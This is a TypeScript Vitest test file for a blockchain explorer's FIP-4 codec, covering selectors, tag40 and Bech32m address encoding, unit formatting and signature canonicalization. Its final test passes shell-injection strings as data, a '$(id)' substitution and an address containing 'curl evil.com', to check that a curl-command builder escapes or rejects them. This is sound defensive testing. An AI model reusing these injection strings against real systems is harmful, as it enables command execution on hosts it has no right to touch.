import { describe, expect, it } from "vitest";
import {
  bytesToHex,
  canonicalizeSignature,
  computeLegacyBalanceKeyHex,
  computeMappingSlotKey,
  decodeFip4Value,
  decodeFortAddress,
  decodeTag40Base36,
  decodeTag40Base36Unchecked,
  deriveTag40,
  encodeFip4Arg,
  encodeFortAddress,
  encodeMethodCall,
  encodeTag40Base36,
  fip4SelectorHex,
  formatTag40,
  formatUnits,
  frc165InterfaceIdHex,
  parseUnits,
  shellSingleQuoteEscape,
  verifyTag40,
  verifyTag40NonZero,
  ZERO_TAG40_STR,
} from "./fip4";
import { buildSafeCurlCommand } from "../components/contract/ContractReadWriteTabs";

/**
 * Protocol parity tests pinned directly against Fortitude `specs/FIXTURES.json`
 * and `specs/FIP-4.md`.
 */
describe("@fortscan/codec FIP-4 & FIXTURES.json protocol parity", () => {
  it("matches every canonical FIP-4 4-byte SHA3-256 selector in specs/FIXTURES.json", () => {
    expect(fip4SelectorHex("init()")).toBe("0x00000000");
    expect(fip4SelectorHex("init(string,string,u8,uint256)")).toBe("0x00000000");
    expect(fip4SelectorHex("supportsInterface(bytes4)")).toBe("0x80ada41b");
    expect(fip4SelectorHex("name()")).toBe("0x07ba2a17");
    expect(fip4SelectorHex("symbol()")).toBe("0x231782d8");
    expect(fip4SelectorHex("decimals()")).toBe("0x5d1fb5f9");
    expect(fip4SelectorHex("iconUrl()")).toBe("0x2ad397d8");
    expect(fip4SelectorHex("totalSupply()")).toBe("0x1f1881f8");
    expect(fip4SelectorHex("balanceOf(tag32)")).toBe("0x8dfff6ad");
    expect(fip4SelectorHex("transfer(tag32,uint256)")).toBe("0x3b1f033a");
    expect(fip4SelectorHex("approve(tag32,uint256)")).toBe("0x6572bdbb");
    expect(fip4SelectorHex("allowance(tag32,tag32)")).toBe("0x9078e1e9");
    expect(fip4SelectorHex("transferFrom(tag32,tag32,uint256)")).toBe("0xbfaf925b");
  });

  it("matches v0.9.4 FRC-165 XOR interface IDs and tag40 selectors", () => {
    expect(frc165InterfaceIdHex(["supportsInterface(bytes4)"])).toBe("0x80ada41b");
    expect(fip4SelectorHex("balanceOf(tag40)")).toBe("0x900a5b6b");
    expect(fip4SelectorHex("transfer(tag40,uint256)")).toBe("0x0983a48d");
    expect(fip4SelectorHex("approve(tag40,uint256)")).toBe("0x3ae532dd");
    expect(fip4SelectorHex("allowance(tag40,tag40)")).toBe("0xc6a48dc1");
    expect(fip4SelectorHex("transferFrom(tag40,tag40,uint256)")).toBe("0x62bc3bd8");
    expect(fip4SelectorHex("transferAndCall(address,uint256,bytes)")).toBe("0x5c766278");
    expect(fip4SelectorHex("onFRC20Received(bytes40,uint256,bytes)")).toBe("0xad537fe0");
    // Canonical v0.9.4 IFRC20 interface ID (`0x4b0d7034`)
    expect(
      frc165InterfaceIdHex([
        "name()",
        "symbol()",
        "decimals()",
        "iconUrl()",
        "totalSupply()",
        "balanceOf(tag40)",
        "transfer(tag40,uint256)",
        "approve(tag40,uint256)",
        "allowance(tag40,tag40)",
        "transferFrom(tag40,tag40,uint256)",
      ])
    ).toBe("0x4b0d7034");
    // Legacy tag32 IFRC20 interface ID still matches historical fixtures
    expect(
      frc165InterfaceIdHex([
        "name()",
        "symbol()",
        "decimals()",
        "iconUrl()",
        "totalSupply()",
        "balanceOf(tag32)",
        "transfer(tag32,uint256)",
        "approve(tag32,uint256)",
        "allowance(tag32,tag32)",
        "transferFrom(tag32,tag32,uint256)",
      ])
    ).toBe("0xb03c3088");
  });

  it("matches v0.9.4 tag40 (ft1... Base36) vectors, ABI encoding/decoding, and mapping slot hashing", () => {
    const dao4314 = "fort1y58r73t770q4scmjg5mr68p0gdes5qm9xvm8nwxk8cdfu7a6w4eq7a4f3h";
    const daoAuth = "ft15ledawwp179ydqloi8l1nprfk57qidevxc26saraespm0die6yt0z32cn04b9l";
    const advisory4314 = "fort1gwf3n5e83anvjfshezm6emh8lvye54acydph3plw5q08v8q6gasqzww66g";
    const advisoryRaw = "789deb4f44f66363ffd4063cee76172af8a68f46cdf672572172db42616ca93b";
    const advisoryTag40 = "ft1bpbohigc6fh1t8wd9njfrlaao6lpcky4k1w04xnlsmymqbb3pup75k0j7swsse";
    const investor4314 = "fort12gnftuytx3x4ktqynkrmavq7chvpa3jpe7ceqwc0lssvcyre5d0s5arcxu";
    const investorRaw = "6d252a3eae68c666ef4e0d242d326b4720c9da6554ca5f5caa881863d151513a";
    const investorTag40 = "ft1al93qwhnh1bds8r2crxpxftq9h9lr4twirbslp6rp8t1z05wi4y338yk7ij8hc";

    expect(formatTag40(advisoryRaw, 4314, advisory4314)).toBe(advisoryTag40);
    expect(formatTag40(investorRaw, 4314, investor4314)).toBe(investorTag40);
    const decodedAuth = decodeTag40Base36(daoAuth, 4314, dao4314);
    expect(encodeTag40Base36(decodedAuth)).toBe(daoAuth);
    expect(verifyTag40NonZero(decodedAuth, 4314, dao4314)).toBe(true);
    expect(verifyTag40(decodedAuth, 4314, advisory4314)).toBe(false);
    expect(verifyTag40(decodedAuth, 4134, dao4314)).toBe(false);

    // Zero sentinel & overflow rejection
    expect(encodeTag40Base36(deriveTag40(new Uint8Array(32), 4314, dao4314))).toBe(ZERO_TAG40_STR);
    expect(() => decodeTag40Base36Unchecked(`ft1${"z".repeat(62)}`)).toThrow(/overflows 40 bytes/i);

    // FIP-4 encode/decode for tag40 & bytes40
    const encTag40 = encodeFip4Arg("tag40", daoAuth, false, { chainId: 4314, contractAddress: dao4314 });
    expect(encTag40.length).toBe(40);
    expect(decodeFip4Value("tag40", encTag40).formatted).toBe(daoAuth);
    expect(() =>
      encodeFip4Arg("tag40", advisoryTag40, false, { chainId: 4314, contractAddress: dao4314 })
    ).toThrow(/checksum mismatch/i);
    expect(() => encodeFip4Arg("tag40", dao4314)).toThrow(/ft1|burn/i);

    const encBytes40 = encodeFip4Arg("bytes40", advisoryTag40, false, {
      chainId: 4314,
      contractAddress: advisory4314,
    });
    expect(encBytes40.length).toBe(40);
    expect(decodeFip4Value("bytes40", encBytes40).formatted).toBe(`0x${bytesToHex(encBytes40)}`);

    // Forlica mapping(tag40 => ...) hashes raw 32-byte tag (tag40[0..32])
    expect(computeMappingSlotKey(1, advisoryTag40, "tag40")).toBe(
      computeMappingSlotKey(1, `0x${advisoryRaw}`, "tag32")
    );
  });

  it("round-trips Bech32m fort1... addresses pinned to FIP-4337 vectors in specs/FIXTURES.json", () => {
    const addr0 = "fort1tpswku9fxx297338ffwuh025pa4ee0yh5qkds9sc7lwt4rd4c3cq58w877";
    const hex0 = "5860eb70a931945f46274a5dcbbd540f6b9cbc97a02cd81618f7dcba8db5c470";
    const decoded = decodeFortAddress(addr0);
    expect(bytesToHex(decoded)).toBe(hex0);
    expect(encodeFortAddress(decoded)).toBe(addr0);
  });

  it("encodes and decodes FIP-4 little-endian primitives, strings, bytes, and arrays", () => {
    const u256 = encodeFip4Arg("uint256", "1500000000000000000");
    expect(u256.length).toBe(32);
    expect(decodeFip4Value("uint256", u256).value).toBe(1500000000000000000n);

    const str = encodeFip4Arg("string", "Fortitude");
    expect(decodeFip4Value("string", str).value).toBe("Fortitude");

    const arr = encodeFip4Arg("u64[]", ["1", "42", "4314"]);
    expect(decodeFip4Value("u64[]", arr).value).toEqual([1n, 42n, 4314n]);
  });

  it("computes deterministic forlica-slots-v1 mapping keys and legacy b:<tag32> keys", () => {
    const slotKey = computeMappingSlotKey(
      1,
      "fort1tpswku9fxx297338ffwuh025pa4ee0yh5qkds9sc7lwt4rd4c3cq58w877",
      "fort1"
    );
    expect(slotKey).toMatch(/^0x[0-9a-f]{64}$/);

    const legacy = computeLegacyBalanceKeyHex(
      "fort1tpswku9fxx297338ffwuh025pa4ee0yh5qkds9sc7lwt4rd4c3cq58w877"
    );
    expect(legacy).toBe("623a5860eb70a931945f46274a5dcbbd540f6b9cbc97a02cd81618f7dcba8db5c470");
  });

  it("formats and parses 18-decimal FORT units cleanly", () => {
    expect(formatUnits(40_120_000n * 10n ** 18n)).toBe("40,120,000");
    expect(formatUnits(1_500_000_000_000_000_000n)).toBe("1.5");
    expect(parseUnits("25.5", 18)).toBe(25_500_000_000_000_000_000n);
    expect(() => parseUnits("1,5", 18)).toThrow();
  });

  it("refuses fort1... Bech32m addresses for tag32 by default to prevent shielded token burns (FORTSCAN-012)", () => {
    const addr = "fort1tpswku9fxx297338ffwuh025pa4ee0yh5qkds9sc7lwt4rd4c3cq58w877";
    expect(() => encodeFip4Arg("tag32", addr)).toThrow(/caller_tag|burn|tag32/i);

    // Explicit 32-byte 64-hex caller_tag succeeds
    const rawTag = "0x" + "ab".repeat(32);
    expect(bytesToHex(encodeFip4Arg("tag32", rawTag))).toBe("ab".repeat(32));

    // Explicitly opted-in verified contract address_hash succeeds
    const optIn = encodeFip4Arg("tag32", addr, false, { allowContractAddressHashForTag32: true });
    expect(optIn.length).toBe(32);
    expect(bytesToHex(optIn)).toBe("5860eb70a931945f46274a5dcbbd540f6b9cbc97a02cd81618f7dcba8db5c470");
  });

  it("canonicalizes nested tuple & 2D array signatures and rejects spoofed/non-canonical grammar (FORTSCAN-002, FORTSCAN-017)", () => {
    expect(canonicalizeSignature("swap((address, uint256), bool)")).toBe(
      "swap((address,uint256),bool)"
    );
    expect(canonicalizeSignature("multiCall((tag32, (uint256, bytes32))[], u64)")).toBe(
      "multiCall((tag32,(uint256,bytes32))[],u64)"
    );
    expect(canonicalizeSignature("batch((u256,uint8)[][],str)")).toBe(
      "batch((uint256,u8)[][],string)"
    );
    for (const bad of [
      "transfer(tag32, uint256 ) (claimAirdrop)",
      "transfer(tag32 FREE_AIRDROP, uint256 BONUS)",
      "foo((tag32) SPOOFED_TEXT)",
      "init(CLAIM FREE TOKENS)",
      "foo((u8,))",
    ]) {
      expect(() => canonicalizeSignature(bad)).toThrow();
    }
  });

  it("rejects encodeMethodCall when declared method.selector disagrees with SHA3-256(signature) (FORTSCAN-002)", () => {
    expect(() =>
      encodeMethodCall(
        {
          name: "claimAirdrop",
          signature: "claimAirdrop(tag32,uint256)",
          selector: "0x3b1f033a", // transfer(tag32,uint256)
          mutability: "nonpayable",
          inputs: [
            { name: "to", type: "tag32" },
            { name: "amount", type: "uint256" },
          ],
          outputs: [{ name: "ok", type: "bool" }],
        },
        ["0x" + "11".repeat(32), "100"]
      )
    ).toThrow(/selector mismatch/i);
  });

  it("safely escapes single quotes and rejects invalid addresses in buildSafeCurlCommand (FORTSCAN-017)", () => {
    expect(shellSingleQuoteEscape("a'b")).toBe("a'\\''b");
    const validAddr = "fort1tpswku9fxx297338ffwuh025pa4ee0yh5qkds9sc7lwt4rd4c3cq58w877";
    const cmd = buildSafeCurlCommand(
      "https://fortscan.grexie.com/rpc/call?q=a'$(id)",
      validAddr,
      "0x1f1881f8"
    );
    expect(cmd).not.toContain("'$(id)'");
    expect(cmd).toContain("'\\''");

    expect(() =>
      buildSafeCurlCommand(
        "https://fortscan.grexie.com/rpc/call",
        "fort1'; curl evil.com #",
        "0x1f1881f8"
      )
    ).toThrow(/invalid/i);
  });
});
